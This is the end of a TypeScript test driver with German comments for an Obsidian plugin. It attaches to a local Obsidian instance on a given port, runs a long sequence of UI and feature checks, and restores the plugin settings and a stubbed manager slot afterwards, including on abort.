  const port = Number(args.value("port"));
  if (!Number.isInteger(port) || port < 1024 || port > 65535) {
    throw new Error("--port <1024-65535> ist Pflicht (Port deiner Zweitinstanz, vom Lock gehalten) — es gibt keinen Standardport.");
  }
  const vaultFilter = args.value("vault") ?? REPO_NAME;
  MODELL_FLAG = args.value("model");
  MUTATION_GR = args.value("mutation");
  if (args.value("stub-laenge") === "kurz") STUB_LAENGE = "kurz";
  if (args.value("stub-stuecke") === "absatz") STUB_STUECKE = "absatz";

  const cdp = await attachTo("workspace", port, vaultFilter);
  if (!cdp) throw new Error(`Kein Obsidian-Fenster fuer Vault "${vaultFilter}" auf Port ${port}.`);
  const warnungen: string[] = [];
  // CORE-TEST-21: der Manager-Slot gehoert nach dem Lauf wieder so, wie er davor war (Fake-Manager zentral und lokal, auch bei Abbruch).
  const slotZustand = async (): Promise<string> => (await cdp.evaluate<{ s: string }>(`const m = app.plugins.plugins[${q(MANAGER_PLUGIN_ID)}]; return { s: !m ? "keiner" : m.__fakeManager || m.api?.__fakeManager ? "fake" : "echt" };`)).s;
  const slotVorher = await slotZustand();
  // Abbruch (Welle 21): ein Schritt fuer alles, was der Lauf im Wirt anlegt — Plugin-Einstellungen (Endpunkte, Wahl, Regler,
  // Logbuch, Denken) und der Manager-Slot. Idempotent (Normalweg im finally UND Ctrl-C), wartet nicht. Angemeldet VOR der ersten
  // Mutation; `einstellungenVorher` ist bis dahin `null`, dann gibt es auch noch nichts zurueckzuschreiben.
  const zustandZurueck = async (): Promise<void> => {
    await entferneFakeManager(cdp, { pluginId: MANAGER_PLUGIN_ID }).catch(() => null);
    if (einstellungenVorher === null) return;
    await cdp.evaluate(`
      const p = app.plugins.plugins[${q(PLUGIN_ID)}];
      if (!p) return { ok: false };
      const vorher = JSON.parse(${q(einstellungenVorher)});
      for (const k of Object.keys(p.settings)) if (!(k in vorher)) delete p.settings[k];
      Object.assign(p.settings, vorher);
      await p.saveSettings();
      return { ok: true };
    `).catch(() => null);
  };
  const zustand = beimAbbruch(zustandZurueck, "Plugin-Einstellungen und Manager-Slot zuruecksetzen");
  try {
    await cdp.mitschnitt((z) => { if (/error|exception/i.test(z)) warnungen.push(`Renderer: ${z}`); });
    await requireVisible(cdp);
    const v = (await cdp.evaluate<{ name: string; basePath: string; configDir: string }>(`return { name: app.vault.getName(), basePath: app.vault.adapter.basePath, configDir: app.vault.configDir };`));
    console.log(`Vault: ${v.name} (${v.basePath})`);
    requireEigenerBuild(join(v.basePath, v.configDir, "plugins", PLUGIN_ID, "main.js"), join(REPO_ROOT, "main.js"), (m) => warnungen.push(m));

    if (argv.includes("--nur-fallback")) {
      await pruefeGrundlage(cdp, v.name);
      await pruefePanel(cdp);
      await pruefeFallback(cdp);
    } else {
      await pruefeGrundlage(cdp, v.name);
      await pruefeCmdEnter(cdp);
      await pruefePanel(cdp);
      await pruefeLauf(cdp);
      await pruefeManager(cdp, port);
      await pruefeApple(cdp, port);
      await pruefeHilfeZeile(cdp, port);
      await pruefeTabOeffnen(cdp);
      await pruefeWarnzeichen(cdp, args.value("bilder") ?? undefined);
      await pruefeLab(cdp);
      await pruefeFallback(cdp);
      await pruefeFrist(cdp);
      await pruefeVerbindung(cdp);
      await pruefeAnfrage(cdp, port);
      await pruefeModellzeile(cdp);
      await pruefeWechsel(cdp, port);
      await pruefeGruppen(cdp);
      await pruefeRundenZeile(cdp);
      await pruefeRueckwahl(cdp);
      await pruefeGemma(cdp);
      await pruefeLinkschutz(cdp);
      await pruefeClaude(cdp, port);
      await pruefeGlobalesModell(cdp, port);
      await pruefeSchliessen(cdp);
      await pruefeBefehlStart(cdp);
      await pruefeKoda(cdp);
      await pruefeStandKit(cdp);
      await pruefeSchluesselServer(cdp, args.value("bilder") ?? undefined);
    }
  } finally {
    await zustand.schliesse();
    if (istAbgebrochen()) return;
    const slotNachher = await slotZustand().catch(() => "unlesbar");
    console.log(`Fake-Manager-Abbau: Slot vorher ${slotVorher}, nachher ${slotNachher}`);
    if (slotNachher !== slotVorher) { warnungen.push(`Manager-Slot nach dem Lauf nicht wiederhergestellt: vorher ${slotVorher}, nachher ${slotNachher}`); process.exitCode = 1; }
    const n = await closeExtraLeaves(cdp).catch(() => 0);
    console.log(`\nAufgeraeumt: ${n} zusaetzliche Leaves geschlossen. Notices: ${await notices(cdp).catch(() => "?")}`);
    cdp.close();
  }
  bilanz.abschluss();
  for (const w of warnungen) console.log(`WARNUNG: ${w}`);
}

runDriver(main);
